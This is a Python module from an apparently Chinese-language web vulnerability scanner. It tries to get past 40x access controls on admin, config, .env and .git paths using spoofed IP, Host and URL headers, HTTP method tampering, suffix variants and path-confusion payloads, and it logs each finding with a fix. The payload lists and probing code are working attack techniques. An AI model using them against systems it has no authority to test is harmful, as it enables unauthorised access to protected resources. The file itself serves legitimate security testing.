"""
40x 状态码绕过检测 POC
基于 Bu-40xbypass 工具思路，集成多种绕过策略:
- IP 伪造 (X-Forwarded-For, X-Real-IP 等)
- Host 伪造 (X-Forwarded-Host 等)
- URL 伪造 (X-Original-URL, X-Rewrite-URL 等)
- HTTP 方法混淆
- 后缀混淆
- 路径混淆
"""
import urllib.parse
from modules.poc.base import BasePOC, ScanResult
from core.config import SEVERITY_HIGH, SEVERITY_MEDIUM


class Bypass40xPOC(BasePOC):
    tags = ["bypass", "40x", "access_control"]
    name = "40x状态码绕过"
    severity = SEVERITY_MEDIUM
    category = "访问控制绕过"

    # 常见敏感路径
    SENSITIVE_PATHS = [
        "/admin", "/admin/", "/administrator", "/manager",
        "/console", "/config", "/settings", "/api/admin",
        "/api/config", "/api/users", "/.env", "/.git/config",
        "/debug", "/actuator", "/server-status", "/swagger-ui.html",
        "/api-docs", "/backup", "/phpinfo.php", "/info.php",
    ]

    # IP 伪造 Headers
    IP_SPOOF_HEADERS = [
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-For": "localhost"},
        {"X-Forwarded-For": "10.0.0.1"},
        {"X-Forwarded-For": "192.168.1.1"},
        {"X-Forwarded-For": "172.16.0.1"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Real-IP": "10.0.0.1"},
        {"X-Client-IP": "127.0.0.1"},
        {"X-Client-IP": "10.0.0.1"},
        {"True-Client-IP": "127.0.0.1"},
        {"True-Client-IP": "10.0.0.1"},
        {"X-Originating-IP": "127.0.0.1"},
        {"X-Remote-IP": "127.0.0.1"},
        {"X-Remote-Addr": "127.0.0.1"},
        {"X-Cluster-Client-IP": "127.0.0.1"},
        {"CF-Connecting-IP": "127.0.0.1"},
        {"X-Forwarded-Host": "127.0.0.1"},
        {"X-Host": "127.0.0.1"},
    ]

    # Host 伪造 Headers
    HOST_SPOOF_HEADERS = [
        {"X-Forwarded-Host": "localhost"},
        {"X-Forwarded-Host": "127.0.0.1"},
        {"X-Host": "localhost"},
        {"X-Host": "127.0.0.1"},
        {"Host": "localhost"},
        {"Host": "127.0.0.1"},
    ]

    # URL 伪造 Headers
    URL_SPOOF_HEADERS = [
        {"X-Original-URL": "/admin"},
        {"X-Original-URL": "/admin/"},
        {"X-Rewrite-URL": "/admin"},
        {"X-Rewrite-URL": "/admin/"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
    ]

    # HTTP 方法混淆
    TAMPER_METHODS = [
        "HEAD", "OPTIONS", "POST", "PUT", "PATCH",
        "DELETE", "TRACE", "CONNECT", "PURGE",
    ]

    # 后缀混淆
    SUFFIX_VARIANTS = [
        ".html", ".htm", ".php", ".asp", ".aspx", ".jsp",
        ".txt", ".json", ".xml", ".csv", ".pdf", ".doc",
        ".xls", ".zip", ".tar.gz", ".bak", ".old", ".swp",
        "~", ".copy", ".temp", ".tmp",
    ]

    # 路径混淆
    PATH_VARIANTS = [
        "/..;/",           # Tomcat/Spring 路径混淆
        "/./",             # 当前目录引用
        "/%2e/",           # URL编码的点
        "/%2e%2e/",        # URL编码的双点
        "/%2e%2e%2f",      # URL编码的 ../
        "/..%00/",         # 空字节
        "/..%0d/",         # 回车
        "/..%0a/",         # 换行
        "/..%09/",         # Tab
        "/..%0d%0a/",      # CRLF
        "/././",           # 多级当前目录
        "//",              # 双斜杠
        "/%20/",           # 空格
        "/%09/",           # Tab
        "/admin~1/",       # Windows 8.3 短文件名
        "/ADMIN/",         # 大写变体
        "/Admin/",         # 混合大小写
    ]

    async def check(self):
        """检测 40x 状态码绕过漏洞"""
        found_any = False

        for path in self.SENSITIVE_PATHS[:8]:  # 限制数量避免请求过多
            url = self.target.base_url.rstrip("/") + path

            # 获取基线
            base_resp = await self.http.get(url, use_cache=False)
            if not base_resp:
                continue
            base_status = base_resp.get("status", 0)

            # 仅当返回 40x 时才尝试绕过
            if base_status not in range(400, 500):
                continue

            # === 策略 1: IP 伪造绕过 ===
            result = await self._try_ip_spoof(url, base_status, path)
            if result:
                found_any = True
                continue

            # === 策略 2: Host 伪造绕过 ===
            result = await self._try_host_spoof(url, base_status, path)
            if result:
                found_any = True
                continue

            # === 策略 3: URL 伪造绕过 ===
            result = await self._try_url_spoof(url, base_status, path)
            if result:
                found_any = True
                continue

            # === 策略 4: HTTP 方法混淆 ===
            result = await self._try_method_tamper(url, base_status, path)
            if result:
                found_any = True
                continue

            # === 策略 5: 后缀混淆 ===
            result = await self._try_suffix_confusion(url, base_status, path)
            if result:
                found_any = True
                continue

            # === 策略 6: 路径混淆 ===
            result = await self._try_path_confusion(url, base_status, path)
            if result:
                found_any = True
                continue

        return found_any if found_any else None

    def _is_bypass_success(self, resp, base_status: int) -> bool:
        """判断绕过是否成功"""
        if not resp:
            return False
        status = resp.get("status", 0)
        # 成功: 状态码变为 2xx 或 3xx，或与基线不同且不再是 4xx
        if 200 <= status < 300:
            return True
        if 300 <= status < 400 and status != base_status:
            return True
        if status not in range(400, 500) and status != base_status:
            return True
        return False

    async def _try_ip_spoof(self, url: str, base_status: int, path: str) -> bool:
        """尝试 IP 伪造绕过"""
        for headers in self.IP_SPOOF_HEADERS:
            resp = await self.http.get(url, headers=headers, use_cache=False)
            if self._is_bypass_success(resp, base_status):
                header_name = list(headers.keys())[0]
                header_val = headers[header_name]
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name,
                    severity=SEVERITY_HIGH,
                    target=url,
                    detail=f"通过 IP 伪造绕过 40x 访问控制 (路径: {path})",
                    evidence=f"Header: {header_name}: {header_val}\n"
                             f"基线状态码: {base_status}\n"
                             f"绕过后状态码: {resp.get('status')}",
                    solution="服务端不应信任客户端传递的 IP 相关 Header；"
                             "使用真实客户端 IP 进行访问控制；"
                             "在反向代理层清除伪造的 IP Header"
                ))
                return True
        return False

    async def _try_host_spoof(self, url: str, base_status: int, path: str) -> bool:
        """尝试 Host 伪造绕过"""
        for headers in self.HOST_SPOOF_HEADERS:
            resp = await self.http.get(url, headers=headers, use_cache=False)
            if self._is_bypass_success(resp, base_status):
                header_name = list(headers.keys())[0]
                header_val = headers[header_name]
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name,
                    severity=SEVERITY_HIGH,
                    target=url,
                    detail=f"通过 Host 伪造绕过 40x 访问控制 (路径: {path})",
                    evidence=f"Header: {header_name}: {header_val}\n"
                             f"基线状态码: {base_status}\n"
                             f"绕过后状态码: {resp.get('status')}",
                    solution="服务端不应信任客户端传递的 Host Header；"
                             "配置白名单限制可访问的 Host"
                ))
                return True
        return False

    async def _try_url_spoof(self, url: str, base_status: int, path: str) -> bool:
        """尝试 URL 伪造绕过 (X-Original-URL, X-Rewrite-URL)"""
        for headers in self.URL_SPOOF_HEADERS:
            # URL 伪造需要配合实际请求路径
            header_name = list(headers.keys())[0]
            header_val = headers[header_name]
            if header_name in ("X-Original-URL", "X-Rewrite-URL"):
                # 设置 header 值为目标路径
                test_headers = {header_name: path}
            else:
                test_headers = headers
            resp = await self.http.get(
                self.target.base_url,
                headers=test_headers,
                use_cache=False,
            )
            if self._is_bypass_success(resp, base_status):
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name,
                    severity=SEVERITY_HIGH,
                    target=url,
                    detail=f"通过 URL 伪造绕过 40x 访问控制 (路径: {path})",
                    evidence=f"Header: {header_name}: {path}\n"
                             f"基线状态码: {base_status}\n"
                             f"绕过后状态码: {resp.get('status')}",
                    solution="服务端不应信任 X-Original-URL / X-Rewrite-URL 等 Header；"
                             "在反向代理层清除这些 Header"
                ))
                return True
        return False

    async def _try_method_tamper(self, url: str, base_status: int, path: str) -> bool:
        """尝试 HTTP 方法混淆绕过"""
        for method in self.TAMPER_METHODS:
            resp = await self.http.request(method, url, use_cache=False)
            if self._is_bypass_success(resp, base_status):
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name,
                    severity=SEVERITY_MEDIUM,
                    target=url,
                    detail=f"通过 HTTP 方法混淆绕过 40x 访问控制 (GET→{method}, 路径: {path})",
                    evidence=f"方法: {method}\n"
                             f"基线状态码: {base_status}\n"
                             f"绕过后状态码: {resp.get('status')}",
                    solution="对所有 HTTP 方法实施统一的访问控制策略；"
                             "限制允许的 HTTP 方法"
                ))
                return True
        return False

    async def _try_suffix_confusion(self, url: str, base_status: int, path: str) -> bool:
        """尝试后缀混淆绕过"""
        # 移除末尾斜杠用于拼接后缀
        base_path = path.rstrip("/")
        for suffix in self.SUFFIX_VARIANTS[:10]:  # 限制数量
            test_url = self.target.base_url.rstrip("/") + base_path + suffix
            resp = await self.http.get(test_url, use_cache=False)
            if self._is_bypass_success(resp, base_status):
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name,
                    severity=SEVERITY_MEDIUM,
                    target=test_url,
                    detail=f"通过后缀混淆绕过 40x 访问控制 (路径: {path} → {path}{suffix})",
                    evidence=f"后缀: {suffix}\n"
                             f"基线状态码: {base_status}\n"
                             f"绕过后状态码: {resp.get('status')}",
                    solution="访问控制不应依赖文件后缀；"
                             "对所有路径统一实施认证"
                ))
                return True
        return False

    async def _try_path_confusion(self, url: str, base_status: int, path: str) -> bool:
        """尝试路径混淆绕过"""
        # 提取路径中的目录部分
        parts = path.strip("/").split("/")
        if len(parts) < 1:
            return False
        target_resource = parts[-1]
        prefix = "/".join(parts[:-1]) if len(parts) > 1 else ""

        for variant in self.PATH_VARIANTS:
            # 构造混淆路径
            if prefix:
                test_path = f"/{prefix}{variant}{target_resource}"
            else:
                test_path = f"{variant}{target_resource}"
            test_url = self.target.base_url.rstrip("/") + test_path

            resp = await self.http.get(test_url, use_cache=False)
            if self._is_bypass_success(resp, base_status):
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name,
                    severity=SEVERITY_HIGH,
                    target=test_url,
                    detail=f"通过路径混淆绕过 40x 访问控制 (路径: {path} → {test_path})",
                    evidence=f"路径变体: {variant}\n"
                             f"基线状态码: {base_status}\n"
                             f"绕过后状态码: {resp.get('status')}",
                    solution="Web 服务器应规范化路径后再进行访问控制判断；"
                             "配置 URL 过滤规则拒绝含特殊字符的路径"
                ))
                return True
        return False
